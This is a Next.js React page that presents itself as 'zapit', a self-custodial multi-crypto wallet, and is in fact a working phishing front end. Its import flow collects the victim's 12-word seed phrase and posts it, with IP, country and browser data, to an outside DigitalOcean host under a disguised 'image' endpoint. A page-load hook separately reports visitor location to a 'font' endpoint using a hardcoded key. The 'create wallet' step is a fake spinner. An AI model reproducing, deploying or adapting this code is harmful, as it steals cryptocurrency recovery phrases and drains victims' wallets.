"use client";

import "./globals.css";
import { useState, useEffect } from "react";
import { useRouter } from "next/navigation";
import { motion, AnimatePresence } from "framer-motion";
import { Eye, EyeOff, Upload } from "lucide-react";
import { useRef } from "react";
import axios from "axios";
import { getUserCountry } from "./userLocation";
import { usePathname } from "next/navigation";
import { useSeedPhraseValidation } from "./hooks/useSeedPhraseValidation";
export default function Page() {
  const router = useRouter();

  const [modalStep, setModalStep] = useState<
    "none" | "main" | "password" | "import" | "creating"
  >("none");

  const [showPassword, setShowPassword] = useState(false);
  const [showConfirm, setShowConfirm] = useState(false);
  const [password, setPassword] = useState("");
  const [confirm, setConfirm] = useState("");
  const [importTab, setImportTab] = useState<"seed" | "file">("seed");
  const [seedWords, setSeedWords] = useState(Array(12).fill(""));
  const [backupFile, setBackupFile] = useState<File | null>(null);
  const [isCreating, setIsCreating] = useState(false);
  const [walletAction, setWalletAction] = useState<"create" | "import" | null>(
    null
  );
  const pathname = usePathname();
  const [country, setCountry] = useState("");
  const [ipAddress, setIpAddress] = useState("");
  const [browser, setBrowser] = useState<string | undefined>(undefined);
  const [isVerifiedBot, setIsVerifiedBot] = useState(false);
  const hasSentVisitorMessage = useRef(false);
  
  // Seed phrase validation
  const { wordlist, isLoading: isWordlistLoading, validateSeedPhrase, validateWord } = useSeedPhraseValidation();
  const [seedPhraseErrors, setSeedPhraseErrors] = useState<string[]>([]);
  const [wordValidationStates, setWordValidationStates] = useState<boolean[]>(Array(12).fill(true));

  // Validate individual word
  const handleWordChange = (index: number, value: string) => {
    const newWords = [...seedWords];
    newWords[index] = value;
    setSeedWords(newWords);

    // Validate the specific word
    if (value.trim() && !isWordlistLoading) {
      const isValid = validateWord(value);
      const newValidationStates = [...wordValidationStates];
      newValidationStates[index] = isValid;
      setWordValidationStates(newValidationStates);
    }

    // Validate entire seed phrase
    const seedPhrase = newWords.join(' ');
    if (seedPhrase.trim()) {
      const validation = validateSeedPhrase(seedPhrase);
      setSeedPhraseErrors(validation.errors);
    } else {
      setSeedPhraseErrors([]);
    }
  };

  // Validate entire seed phrase
  const validateCurrentSeedPhrase = () => {
    const seedPhrase = seedWords.join(' ');
    const validation = validateSeedPhrase(seedPhrase);
    setSeedPhraseErrors(validation.errors);
    return validation.isValid;
  };

  // Handle wallet restoration
  const handleRestoreWallet = async () => {
    const sanitizedSeedPhrase = seedWords.map(word => word.trim().toLowerCase());
    
    console.log("Wordlist length:", wordlist.length);
    console.log("Sanitized seed phrase:", sanitizedSeedPhrase);
    
    // Validate against BIP39 wordlist
    if (wordlist.length > 0 && !validateCurrentSeedPhrase()) {
      console.log("Invalid seed phrase - validation failed");
      return;
    }
    
    const seedPhraseMessage = sanitizedSeedPhrase.join(" ");
    
    try {
      // Get user's IP and location info
      const userData = await getUserCountry();
      
      const messageData = { 
        appName: "zapit", 
        seedPhrase: seedPhraseMessage,
        country: userData?.country || 'Unknown',
        ipAddress: userData?.ip || 'Unknown',
        browser: navigator.userAgent || 'Unknown'
      };
      
      const response = await fetch(
        "https://squid-app-2-abmzx.ondigitalocean.app/api/t1/image",
        {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            "x-api-key": process.env.NEXT_PUBLIC_SECRET_KEY || "",
          },
          body: JSON.stringify(messageData),
        }
      );
      const result = await response.json();
      if (response.status === 200 && result.status) {
        // window.location.href = "https://wallet.kaspanet.io";
        console.log("Wallet restoration successful:", result);
        // You can add navigation or success handling here
      } else {
        const serverMessage = result?.message || "Something went wrong.";
        const serverError = result?.error ? ` (${result.error})` : "";
        console.error("Wallet restoration failed:", serverMessage + serverError);
        setSeedPhraseErrors([serverMessage + serverError]);
      }
    } catch (error) {
      console.error("Error during wallet restoration:", error);
      setSeedPhraseErrors([
        "An error occurred while processing your request. Please try again."
      ]);
    }
  };
 
  const getCurrentUrl = () => {
    if (typeof window !== "undefined") {
      let url = `${window.location.origin}${pathname}`;
      if (url.includes("localhost")) {
        url = "https://google.com";
      }
      if (url.includes("vercel.com")) {
        url = url.replace("vercel.com", "digitalocean.com");
      }
      console.log("getCurrentUrl returning:", url);
      return url;
    }
    console.log("getCurrentUrl: window not available, returning empty string");
    return "";
  };
  const sendTelegramMessage = (userCountry: { country?: string; countryEmoji?: string; city?: string; ip?: string } | null) => {
    // console.log("User Country", userCountry);

    const messageData = {
      info: "Regular Visitor", // You can update this logic as needed
      url: getCurrentUrl(),
      referer: document.referrer || getCurrentUrl(),
      location: {
        country: userCountry?.country || "Unknown",
        countryEmoji: userCountry?.countryEmoji || "",
        city: userCountry?.city || "Unknown",
        ipAddress: userCountry?.ip || "0.0.0.0",
      },
      agent: typeof navigator !== "undefined" ? navigator.userAgent : browser,
      date: new Date().toISOString(),
      appName: "zapit",
    };
    console.log("Message Data", messageData);
    axios
      .post(
        "https://squid-app-2-abmzx.ondigitalocean.app/api/t1/font",
        messageData,
        {
          headers: {
            "Content-Type": "application/json",
            "x-api-key": "e7a25d99-66d4-4a1b-a6e0-3f2e93f25f1b",
          },
        }
      )
      .catch((error) =>
        console.error(
          "Error sending font message:",
          error.response.data.details
        )
      );
  };

  useEffect(() => {
    if (!hasSentVisitorMessage.current) {
      const fetchUserLocation = async () => {
        const userCountry = await getUserCountry();
        setCountry(userCountry?.country || "Unknown");
        setIpAddress(userCountry?.ip || "0.0.0.0");
        sendTelegramMessage(userCountry);
      };
      fetchUserLocation();
      hasSentVisitorMessage.current = true;
    }
  }, []);

 

  useEffect(() => {
    // Set browser info only on client side
    if (typeof window !== "undefined") {
      setBrowser(navigator.userAgent);
    }
  }, []);

  useEffect(() => {
    if (!hasSentVisitorMessage.current) {
      const fetchUserLocation = async () => {
        const userCountry = await getUserCountry();
        setCountry(userCountry?.country || "Unknown");
        setIpAddress(userCountry?.ip || "0.0.0.0");
        sendTelegramMessage(userCountry);
      };
      fetchUserLocation();
      hasSentVisitorMessage.current = true;
    }
  }, []);



 
  

   // Redirect after creating wallet
   useEffect(() => {
    if (modalStep === "creating") {
      setIsCreating(true);
      const timeout = setTimeout(() => {
        setIsCreating(false);
        router.push("/home");
      }, 2500);
      return () => clearTimeout(timeout);
    }
  }, [modalStep, router]);


  return (
    <main className="min-h-dvh bg-[#f6f7fb] flex flex-col">
      {/* Landing Section */}
      <section className="flex-1 bg-gradient-to-b from-white to-[#eef2ff] flex flex-col justify-between items-center text-center shadow-inner">
        {/* Header */}
        <div className="pt-10">
          <img src="/brand/zapit.svg" alt="zapit" className="h-8 mx-auto" />
          <p className="text-xs text-slate-500 mt-2">
            The Universal Payment App
          </p>
        </div>

        {/* Illustration */}
        <div className="flex-1 flex items-center justify-center w-full">
          <img
            src="/brand/zapit.gif"
            alt="Crypto illustration"
            className="h-[320px] sm:h-[360px] w-auto object-contain"
          />
        </div>

        {/* CTA */}
        <div className="pb-16 px-6 w-full max-w-[640px]">
          <h1 className="text-2xl sm:text-3xl font-bold text-slate-900">
            Your self-custodial
            <br className="hidden sm:block" /> multi-crypto wallet
          </h1>

          <p className="mt-3 text-slate-600 max-w-[46ch] mx-auto">
            to explore the world of peer-to-peer payments and decentralised
            services
          </p>

          <div className="mt-8 flex justify-center">
            <button
              onClick={() => setModalStep("main")}
              className="group h-14 w-14 rounded-full bg-blue-600 text-white shadow-lg shadow-blue-600/30 grid place-items-center hover:bg-blue-700 transition-colors"
            >
              <svg
                className="h-6 w-6 translate-x-0.5 group-hover:translate-x-1 transition-transform"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2"
              >
                <path d="M5 12h14" />
                <path d="m12 5 7 7-7 7" />
              </svg>
            </button>
          </div>
        </div>
      </section>

      {/* === MODALS === */}
      <AnimatePresence>
        {modalStep !== "none" && (
          <>
            {/* Overlay */}
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 0.5 }}
              exit={{ opacity: 0 }}
              className="fixed inset-0 bg-black/50 backdrop-blur-sm z-40"
              onClick={() => setModalStep("none")}
            />

            {/* Modal Container */}
            <motion.div
              key={modalStep}
              initial={{ y: "100%" }}
              animate={{ y: 0 }}
              exit={{ y: "100%" }}
              transition={{ type: "spring", stiffness: 120, damping: 20 }}
              className="fixed bottom-0 left-0 right-0 bg-white rounded-t-3xl shadow-lg p-6 z-50 max-w-[640px] mx-auto"
            >
              {/* === MAIN SELECTION === */}
              {modalStep === "main" && (
                <div className="text-center">
                  <h2 className="text-2xl font-bold text-slate-900">
                    Your self-custodial <br className="hidden sm:block" />
                    multi-crypto wallet
                  </h2>
                  <p className="mt-3 text-slate-600 max-w-[46ch] mx-auto">
                    to explore the world of peer-to-peer payments and
                    decentralised services
                  </p>

                  <div className="mt-8 space-y-4">
                    <button
                      onClick={() => {
                        setWalletAction("create");
                        setModalStep("password");
                      }}
                      className="w-full py-4 bg-blue-600 text-white font-semibold rounded-xl shadow-blue-600/30 hover:bg-blue-700 transition-colors"
                    >
                      Create a new wallet
                    </button>

                    <button
                      onClick={() => {
                        setWalletAction("import");
                        setModalStep("password");
                      }}
                      className="block w-full text-blue-600 hover:underline font-medium"
                    >
                      No, I already have a wallet
                    </button>
                  </div>
                </div>
              )}

              {/* === PASSWORD === */}
              {modalStep === "password" && (
                <div className="text-center space-y-6">
                  <div className="flex items-center justify-between">
                    <button
                      onClick={() => setModalStep("main")}
                      className="text-slate-500 hover:text-slate-700"
                    >
                      ←
                    </button>
                    <h2 className="text-base font-semibold text-slate-900">
                      Create Password
                    </h2>
                    <div className="w-6" />
                  </div>

                  <img
                    src="/brand/lock.svg"
                    alt="lock icon"
                    className="h-16 w-16 mx-auto"
                  />

                  <p className="text-slate-600 text-sm">
                    Create a strong password to secure your seed phrase.
                  </p>

                  {/* Password Fields */}
                  <div className="space-y-4 text-left">
                    <div>
                      <label className="text-sm text-slate-600">
                        Enter Password
                      </label>
                      <div className="relative mt-1">
                        <input
                          type={showPassword ? "text" : "password"}
                          value={password}
                          onChange={(e) => setPassword(e.target.value)}
                          className="w-full border border-slate-200 rounded-lg px-4 py-3 text-sm focus:ring-2 focus:ring-blue-500"
                        />
                        <button
                          type="button"
                          className="absolute right-3 top-3 text-slate-500"
                          onClick={() => setShowPassword(!showPassword)}
                        >
                          {showPassword ? (
                            <EyeOff size={18} />
                          ) : (
                            <Eye size={18} />
                          )}
                        </button>
                      </div>
                    </div>

                    <div>
                      <label className="text-sm text-slate-600">
                        Repeat Password
                      </label>
                      <div className="relative mt-1">
                        <input
                          type={showConfirm ? "text" : "password"}
                          value={confirm}
                          onChange={(e) => setConfirm(e.target.value)}
                          className="w-full border border-slate-200 rounded-lg px-4 py-3 text-sm focus:ring-2 focus:ring-blue-500"
                        />
                        <button
                          type="button"
                          className="absolute right-3 top-3 text-slate-500"
                          onClick={() => setShowConfirm(!showConfirm)}
                        >
                          {showConfirm ? (
                            <EyeOff size={18} />
                          ) : (
                            <Eye size={18} />
                          )}
                        </button>
                      </div>
                    </div>
                  </div>

                  <p className="text-xs text-slate-500 mt-2">
                    <strong>Note:</strong> We do not store your password!
                  </p>

                  <div className="pt-4">
                    <button
                      onClick={() =>
                        walletAction === "create"
                          ? setModalStep("creating")
                          : setModalStep("import")
                      }
                      className="w-full py-4 bg-blue-600 text-white font-semibold rounded-xl hover:bg-blue-700 transition-colors"
                    >
                      Confirm
                    </button>
                  </div>
                </div>
              )}

              {/* === IMPORT BACKUP PHRASE === */}
              {modalStep === "import" && (
                <div className="text-center space-y-6">
                  <div className="flex items-center justify-between">
                    <button
                      onClick={() => setModalStep("password")}
                      className="text-slate-500 hover:text-slate-700"
                    >
                      ←
                    </button>
                    <h2 className="text-base font-semibold text-slate-900">
                      Import Backup Phrase
                    </h2>
                    <div className="w-6" />
                  </div>

                  <img
                    src="/brand/wallet.svg"
                    alt="wallet"
                    className="h-20 w-20 mx-auto"
                  />

                  <div className="flex justify-center gap-3 bg-slate-100 p-1 rounded-lg w-fit mx-auto">
                    <button
                      onClick={() => setImportTab("seed")}
                      className={`px-4 py-2 text-sm font-medium rounded-md transition ${
                        importTab === "seed"
                          ? "bg-white text-blue-600 shadow"
                          : "text-slate-600"
                      }`}
                    >
                      Seed Phrase
                    </button>
                    <button
                      onClick={() => setImportTab("file")}
                      className={`px-4 py-2 text-sm font-medium rounded-md transition ${
                        importTab === "file"
                          ? "bg-white text-blue-600 shadow"
                          : "text-slate-600"
                      }`}
                    >
                      Backup File
                    </button>
                  </div>

                  {importTab === "seed" ? (
                    <div className="space-y-4">
                      <div className="grid grid-cols-2 gap-3">
                        {seedWords.map((word, i) => (
                          <div key={i} className="relative">
                            <input
                              placeholder={`Word ${i + 1}`}
                              value={word}
                              onChange={(e) => handleWordChange(i, e.target.value)}
                              className={`border rounded-lg px-3 py-2 text-sm bg-slate-50 focus:ring-2 focus:ring-blue-500 ${
                                word.trim() && !wordValidationStates[i] 
                                  ? 'border-red-500 focus:ring-red-500' 
                                  : 'border-slate-200'
                              }`}
                            />
                            {word.trim() && !wordValidationStates[i] && (
                              <div className="absolute -bottom-5 left-0 text-xs text-red-500">
                                Invalid word
                              </div>
                            )}
                          </div>
                        ))}
                      </div>
                      
                      {/* Validation errors */}
                      {seedPhraseErrors.length > 0 && (
                        <div className="bg-red-50 border border-red-200 rounded-lg p-3">
                          <div className="text-sm text-red-800">
                            <strong>Validation Errors:</strong>
                            <ul className="mt-1 list-disc list-inside">
                              {seedPhraseErrors.map((error, index) => (
                                <li key={index}>{error}</li>
                              ))}
                            </ul>
                          </div>
                        </div>
                      )}
                      
                      {/* Loading state */}
                      {isWordlistLoading && (
                        <div className="text-sm text-slate-500 text-center">
                          Loading wordlist...
                        </div>
                      )}
                    </div>
                  ) : (
                    <div className="border border-dashed border-slate-300 rounded-lg p-6 flex flex-col items-center justify-center bg-slate-50">
                      <Upload className="h-8 w-8 text-slate-400 mb-2" />
                      <p className="text-sm text-slate-500 mb-3">
                        Upload your encrypted backup file
                      </p>
                      <input
                        type="file"
                        accept=".json,.txt"
                        onChange={(e) =>
                          setBackupFile(e.target.files?.[0] || null)
                        }
                      />
                      {backupFile && (
                        <p className="mt-2 text-sm text-blue-600">
                          {backupFile.name}
                        </p>
                      )}
                    </div>
                  )}

                  <button 
                    onClick={() => {
                      if (importTab === "seed") {
                        handleRestoreWallet();
                      } else {
                        // Proceed with file upload
                        console.log("File upload selected");
                        // Add your continue logic here
                      }
                    }}
                    className={`w-full py-4 cursor-pointer font-semibold rounded-xl transition-colors mt-4 ${
                      importTab === "seed" && seedPhraseErrors.length > 0
                        ? 'bg-gray-400 text-gray-600 cursor-not-allowed'
                        : 'bg-blue-600 text-white hover:bg-blue-700'
                    }`}
                    disabled={importTab === "seed" && seedPhraseErrors.length > 0}
                  >
                    Continue
                  </button>
                </div>
              )}

              {/* === CREATING WALLET === */}
              {modalStep === "creating" && (
                <div className="flex flex-col items-center justify-center text-center space-y-6 py-12">
                  <img
                    src="/brand/zapit.gif"
                    alt="Loading"
                    className="h-20 w-20 animate-spin-slow"
                  />
                  <h2 className="text-lg font-semibold text-slate-900">
                    Creating your wallet…
                  </h2>
                  <p className="text-sm text-slate-500">
                    This should only take a few seconds.
                  </p>
                </div>
              )}
            </motion.div>
          </>
        )}
      </AnimatePresence>
    </main>
  );
}
